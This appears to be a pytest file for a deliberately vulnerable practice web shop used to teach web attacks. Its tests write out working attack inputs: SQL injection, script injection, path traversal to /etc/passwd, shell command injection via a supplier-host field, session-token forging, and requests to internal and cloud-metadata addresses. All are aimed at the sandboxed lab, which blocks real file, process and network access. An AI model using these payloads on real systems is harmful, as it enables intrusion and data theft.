"""The practice shop: every weakness works, the repaired copy closes it, and nothing real is reachable."""

from __future__ import annotations

import http.client
import socket
import subprocess
import sys
import threading
from pathlib import Path
from urllib.parse import quote

import pytest

from axiom_ai_engine import practice_lab as lab
from axiom_ai_engine.practice_lab import FINDS, Shop, code_for, read_token, sign_token

NUMBER = "K7QF2M9X"


def get(shop, target, **cookies):
    return shop.respond("GET", target, None, cookies)[2]


def attacks(shop):
    """What a learner does for each find, and the page they get."""
    def staff():
        return [shop.respond("POST", "/staff", {"user": "mina", "password": word})[2] for word in lab.PASSWORDS]

    def forged():
        customer = shop.respond("GET", "/")[1]["Set-Cookie"].split(";")[0].removeprefix("session=")
        secret = next((word for word in lab.SECRETS if read_token(customer, word)), "")
        return sign_token("manager", "Me", secret)

    def preview(address):
        return get(shop, "/manager?preview=" + quote(address, safe=""), session=forged())

    return {
        "counter": lambda: shop.counter().decode(),
        "leftover": lambda: get(shop, f"/{shop.folder}/notes.txt"),
        "weak-password": lambda: " ".join(staff()),
        "receipts": lambda: " ".join(get(shop, f"/receipt?id={number}") for number in range(shop.mine - 15, shop.mine + 1)),
        "database": lambda: get(shop, "/search?q=" + quote("zzz' UNION SELECT author, note FROM staff_notes --")),
        "message": lambda: shop.respond("POST", "/message", {"text": "<script>alert(1)</script>"})[2],
        "role": lambda: get(shop, "/manager", role="manager"),
        "download": lambda: get(shop, "/download?file=../settings.txt"),
        "stock-check": lambda: get(shop, "/supplier?host=" + quote("flour.example; cat stock/supplier-notes.txt")),
        "source": lambda: get(shop, "/app.py.bak"),
        "token": lambda: get(shop, "/manager", session=forged()),
        "internal": lambda: preview("http://stock.internal/"),
        "deploy": lambda: preview(f"http://release.internal/release?key={shop.key}"),
    }


CASES = [(level, find) for level in FINDS for find in FINDS[level]]


@pytest.mark.parametrize("level,find", CASES)
def test_each_weakness_gives_its_code_and_the_repair_closes_it(level, find):
    open_shop, repaired = Shop(level, NUMBER), Shop(level, NUMBER, fixed=True)
    assert code_for(NUMBER, find) in attacks(open_shop)[find]()
    assert code_for(NUMBER, find) not in attacks(repaired)[find]()


@pytest.mark.parametrize("level", list(FINDS))
def test_ordinary_visitors_see_no_code(level):
    shop = Shop(level, NUMBER)
    seen = " ".join(get(shop, target) for target in ("/", "/robots.txt", f"/receipt?id={shop.mine}", "/staff", "/search?q=tart", "/message", "/account", "/manager", "/download?file=spring.txt", "/supplier?host=flour.example", "/log"))
    seen += shop.respond("POST", "/message", {"text": "Do you have rye on Sundays?"})[2]
    assert not [find for find, code in shop.code.items() if code in seen]
    assert "Lemon tart" in seen or level != 2


def test_codes_belong_to_one_test():
    codes = {code_for(number, find) for number in (NUMBER, "ABCDEFGH", lab.PRACTICE) for _level, find in CASES}
    assert len(codes) == 3 * len(CASES)
    assert code_for("k7qf2m9x ", "receipts") == code_for(NUMBER, "receipts")


@pytest.mark.parametrize("typed", ["'; DROP TABLE products --", "' ; ATTACH DATABASE '/tmp/x' AS x --", "' UNION SELECT load_extension('x'), 1 --", "' UNION SELECT writefile('x','y'), 1 --"])
def test_the_database_can_only_be_read(typed):
    shop = Shop(2, NUMBER)
    assert "Database error" in get(shop, "/search?q=" + quote(typed))
    assert "Sourdough" in get(shop, "/search?q=Sour")
    with pytest.raises(lab.sqlite3.DatabaseError):
        shop.db.execute("ATTACH DATABASE 'x.db' AS x")


def test_files_commands_and_addresses_reach_nothing_real(monkeypatch):
    def refuse(*_args, **_kwargs):
        raise AssertionError("the shop reached for the real computer")
    shop, other = Shop(2, NUMBER), Shop(3, NUMBER)
    page = lambda address: get(other, "/manager?preview=" + quote(address, safe=""), session=sign_token("manager", "Me", other.secret))
    monkeypatch.setattr("builtins.open", refuse)
    monkeypatch.setattr(subprocess, "Popen", refuse)
    monkeypatch.setattr(socket, "create_connection", refuse)
    monkeypatch.setattr(socket.socket, "connect", refuse)
    assert "Can't find /etc/passwd" in get(shop, "/download?file=../../../../etc/passwd")
    assert "no such file" in get(shop, "/supplier?host=" + quote("x; cat /etc/passwd"))
    assert "command not found" in get(shop, "/supplier?host=" + quote("x && curl http://example.com"))
    for address in ("http://127.0.0.1:8088/", "http://169.254.169.254/latest", "file:///etc/passwd", "http://example.com"):
        assert "No answer" in page(address)
    assert "an address" in page("http://[bad") and other.respond("GET", "//[bad")[0] == 400


def test_the_real_servers_answer_this_computer_only():
    servers = lab.open_shop(Shop(1, NUMBER), 0, 0)
    try:
        for server in servers:
            assert server.server_address[0] == "127.0.0.1"
            threading.Thread(target=server.serve_forever, daemon=True).start()
        web, counter = (server.server_address[1] for server in servers)

        def ask(host, method="GET", body=None):
            connection = http.client.HTTPConnection("127.0.0.1", web, timeout=10)
            connection.request(method, "/staff", body, {"Host": host})
            reply = connection.getresponse()
            return reply.status, reply.read().decode()
        assert ask("localhost:8088")[0] == 200
        assert ask("attacker.example")[0] == 403
        assert "Wrong user name" in ask("127.0.0.1", "POST", "user=mina&password=no")[1]
        with socket.create_connection(("127.0.0.1", counter), timeout=10) as line:
            assert code_for(NUMBER, "counter") in line.recv(500).decode()
    finally:
        for server in servers:
            server.shutdown()
            server.server_close()


def test_it_runs_as_one_copied_file(tmp_path):
    copied = tmp_path / "practice_lab.py"
    copied.write_bytes(Path(lab.__file__).read_bytes())
    said = subprocess.run([sys.executable, "-I", str(copied), "--test", "nope"], capture_output=True, text=True, timeout=60)
    assert said.returncode == 2 and "8 letters and digits" in said.stdout
